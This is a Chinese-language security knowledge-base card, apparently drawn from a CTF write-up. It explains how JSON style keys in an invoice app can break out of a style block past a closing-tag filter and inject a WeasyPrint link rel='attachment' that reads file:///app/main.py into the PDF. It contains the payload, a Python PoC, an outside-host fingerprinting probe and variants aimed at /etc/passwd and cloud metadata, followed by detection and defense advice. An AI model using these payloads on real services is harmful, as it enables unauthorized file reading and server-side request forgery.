---
id: web-generic-ssrf-weasyprint-invoice-json-style-breakout-attachment-file-read
title: 发票 JSON 的样式键拼进 HTML style 块：用 }</style//<img …> 绕过 </*> 过滤注入 link rel=attachment，借 WeasyPrint 把 file:///app/main.py 附入 PDF
type: scenario
domain: web
path: web/generic/ssrf
technique: weasyprint-invoice-json-style-breakout-attachment-file-read
tags:
- ssrf
- lfi
- file-read
- weasyprint
- pdf
- html-injection
- css-injection
- style-breakout
- json-injection
- filter-bypass
- flask
- invoice
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:11:59+08:00'
  notes: 已对照原文与截图03核对：newInvoice.js 的 preview/pdfize 端点、styles.body background-image url 触发 WeasyPrint 44 UA、pull 177 的 link rel=attachment 读文件特性、最终 JSON 样式属性名 payload 绕过闭合标签过滤注入 file:///app/main.py、PDF 附件面板显示 main.py(3KB) 均与原文一致；卡中 HTML 解析对 </style//...> 的吞并解释符合 HTML5 结束标签属性状态；dedup 判 new（top related 为直接的 WeasyPrint attachment 基础卡，cos 0.863，入口与过滤绕过不同，非同链；重跑 dedup 时首次返回空候选，重试后正常）；未设 affected_versions；未复跑。
url: /docs/web/generic/ssrf/web-generic-ssrf-weasyprint-invoice-json-style-breakout-attachment-file-read/
draft: false
kb_aliases:
- WeasyPrint 样式注入附件读取
- 发票 JSON 注入 HTML
- style 标签逃逸
- '}</style// 绕过过滤'
- link rel=attachment 注入
- 发票 PDF 任意文件读取
- CSS 属性名注入
---

## 一句话结论

发票应用的 `/invoices/preview?d=<JSON>` 与 `/invoices/pdfize?d=<JSON>` 把 `d` 的 JSON（含 `styles.body` 的「CSS 属性名 → 值」映射）直接拼进带 `<style>` 的 HTML 模板，再交给 WeasyPrint 渲染成 PDF；把 CSS 属性名写成 `}</style//<img src='http://mydomain.com.br'><link rel='attachment' href='file:///app/main.py'><style> body: {  background-color`、值填 `white`，即可绕过对完整闭合标签 `</*>` 的拦截，注入 `<link rel='attachment' href='file:///app/main.py'>`，让 WeasyPrint 把服务器本地文件作为 PDF 附件嵌入——下载 `style_invoice.pdf` 后在附件面板读到 `/app/main.py`。

## 原理

- **注入面**：模板把 JSON 的字段值以及 `styles` 映射（`{"body": {"<CSS属性名>": "<值>"}}`）用字符串拼接写进 HTML 的 `<style>` 块，属性名与值都是攻击者可控的。原文先把 `companyName`/`email` 写成 `</style`、`date` 写成 `<html` 等，验证了字段值同样进模板；最终利用的是 CSS 属性名这个注入口。
- **过滤与绕过**：后端会拒绝/清洗形如 `</*>` 的完整闭合标签串（如 `</style>`）。作者用 `//` 代替 `>` 结束闭合标签：`</style//<img src='http://mydomain.com.br'>`。HTML 解析器（WeasyPrint 用的 HTML5 解析器）在标签名 `style` 后遇到 `/` 进入自闭合/属性状态，把 `//<img`、`src='...'` 当作属性吞掉，直到紧随其后的 `<img src='...'>` 那个 `>` 才结束这个结束标签——浏览器/解析器仍得到合法的 `</style>` 结束标签，而字面串里并不出现 `</style>` 这种连续闭合标签模式，过滤匹配不到。
- **注入真标签**：结束标签一闭合，后面的 `<link rel='attachment' href='file:///app/main.py'>` 就被当作真实元素解析；结尾的 `<style> body: {  background-color` 重新打开 `<style>`，让模板原本追加的 `: white; ...` 等 CSS 接在合法块内，文档结构保持完整。
- **为什么 attachment 读文件**：WeasyPrint 支持 `<link rel="attachment" href="URL">`（“PDF 附件”特性，按 URL 读取资源并作为 PDF 附件嵌入），未限制 `file://`——`file:///app/main.py` 被渲染进程以自身权限读取并附入 PDF。该规则与 [[web-generic-ssrf-weasyprint-attachment-file-read]] 相同，本草稿的增量在“结构化 JSON/样式键 → style 块逃逸 → 绕过 `</*>` 过滤”这条入口链。
- **引擎指纹**：`styles.body` 的 `background-image: url('http://attacker/')` 会让 WeasyPrint 发起 HTTP 请求，请求头 `User-Agent: WeasyPrint 44 (http://weasyprint.org/)` 直接暴露引擎与版本。
- **入口来源**：`/invoices/new` 页面 `newInvoice.js` 的 `encodeInvoice()` 把表单打包为 JSON 放入 `d=`，`preview()` 请求 `/invoices/preview?d=`，`savePDF()` 请求 `/invoices/pdfize?d=`——攻击者可直接手工构造 `d` 而不走前端。

## 触发条件

- 应用把攻击者可提交的 JSON 字段 / CSS 样式映射拼进 HTML（字符串拼接模板），并交给 WeasyPrint（或同类 HTML→PDF 引擎）渲染成 PDF 返回下载。
- 渲染进程允许 `file://` 且对目标文件有读权限（以 Web 服务账号身份）。
- 生成的 PDF 可被下载/读取。
- 攻击者可访问发票生成接口（`/invoices/preview`、`/invoices/pdfize`），并能提交自构的 `d` JSON 参数（不限于前端表单字段）。
- 若服务端对 `</...>` 闭合标签有过滤，需要能找到不完整闭合的 bypass（如 `//` 后借下一个 `>` 收尾）。

## 利用步骤

1. 看 `/invoices/new` 的 `newInvoice.js`：`encodeInvoice()` 产出 JSON，`preview()`→`/invoices/preview?d=`、`savePDF()`→`/invoices/pdfize?d=`，两个端点都吃同一份 JSON（先用 curl 发最小合法 JSON 确认）。
2. 试 SSTI（`{{7*7}}`）无果；试在字段里放 `</style`、`<html` 等看回显，确认 JSON 值被直接拼进 HTML。
3. 探引擎：`{"styles":{"body":{"background-image":"url('http://attacker/')"}}}`，在自建服务器看到 `User-Agent: WeasyPrint 44`。
4. 构造最终 payload：`styles.body` 的属性名 = `}</style//<img src='http://mydomain.com.br'><link rel='attachment' href='file:///app/main.py'><style> body: {  background-color`，属性值 = `white`。
5. 请求 `/invoices/pdfize?d=<URL编码的JSON>`，把响应存成 `style_invoice.pdf`。
6. 打开 PDF 的附件（Attachments）面板可见 `main.py`（约 3 KB）；导出附件内容即 `/app/main.py` 源码（flag 在里）。

## PoC

```python
import json, requests

BASE = 'http://localhost:81'   # 经 SSH 反向转发映射到本地的内网发票应用
key = ("}</style//<img src='http://mydomain.com.br'>"
       "<link rel='attachment' href='file:///app/main.py'>"
       "<style> body: {  background-color")

invoice = {
    "companyName": "", "email": "", "invoiceNumber": "1", "date": "html", "<": ">",
    "items": [["1", "item", "item", "2"], ["1", "item", "item", "2"]],
    "styles": {"body": {key: "white"}},
}
r = requests.get(BASE + '/invoices/pdfize', params={'d': json.dumps(invoice)}, timeout=20)
open('style_invoice.pdf', 'wb').write(r.content)
# 用 PDF 阅读器附件面板或 binwalk -e / pypdf 提取内嵌附件 main.py
```

注：PoC 按原文 payload 整理（`mydomain.com.br` 等为占位）；原文用浏览器/`curl -g` 提交同一 `d=` JSON 到 `/invoices/pdfize` 得到带附件 main.py 的 PDF；未在本机复跑。

## 变体与关联

- 同 sink 基础卡：[[web-generic-ssrf-weasyprint-attachment-file-read]]（直接向 HTML→PDF 接口投递恶意 HTML 的 `<link rel="attachment" href="file:///flag">`）。
- 同类转换器读本地文件：[[web-generic-ssrf-pd4ml-attachment-file-read-dynamodb-poison]]、[[web-generic-ssrf-docx-converter-image-local-file-read]]。
- 本例入口的鉴权缺陷：[[web-generic-jwt-unverified-signature-payload-tamper]]（Flask JWT/session 相关）。
- 变体：注入点也可以是 JSON 字段值（`companyName` 等）而非 CSS 属性名；闭合 bypass 可用 `</style//` 后借任意带 `>` 的标签收尾，或换 `</style/*`、大小写、`</style `（空格）等，视过滤正则而变；读文件换成 `/etc/passwd`、源码、云元数据（`http://`）等；外带可借 `background-image: url()`、`@font-face` 等触发请求。
- 边界：WeasyPrint 被自定义 URL fetcher 限制为 http/https（file 被禁）；模板对 `{`/`}`、`<`/`>` 全量转义且不允许 styles 键自由命名；生成的 PDF 不返回给攻击者；渲染进程被 sandbox/chroot 限制读不到目标文件。

## 检测与防御

- 检测：请求 `d=` JSON 中出现 `</style`、`<link`、`rel=attachment`、`file://`、`//<img` 等片段；渲染进程异常打开 `/app/main.py` 等本地路径；WeasyPrint 向陌生域名发起 `background-image` 请求（看出口日志/UA）；PDF 中出现附件。
- 防御：不要拼接 JSON 字段/样式键进 HTML——用模板引擎对所有变量默认转义，`styles` 只允许白名单属性名与安全值（颜色、长度枚举）而不是任意键；升级 WeasyPrint 并为其配置只允许 http/https 的 URL fetcher、禁用 `file://` 或使用沙箱；渲染进程最小权限；过滤只是补丁，不能靠 `</*>` 正则。
